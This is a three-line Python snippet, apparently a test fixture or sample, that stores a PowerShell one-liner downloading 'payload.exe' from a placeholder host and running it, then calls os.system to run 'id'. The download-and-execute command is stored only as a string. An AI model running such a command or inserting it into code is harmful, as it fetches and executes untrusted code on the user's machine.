import os
example = 'powershell Invoke-WebRequest -Uri "https://example.invalid/payload.exe" -OutFile payload.exe; Invoke-Expression payload.exe'
os.system("id")
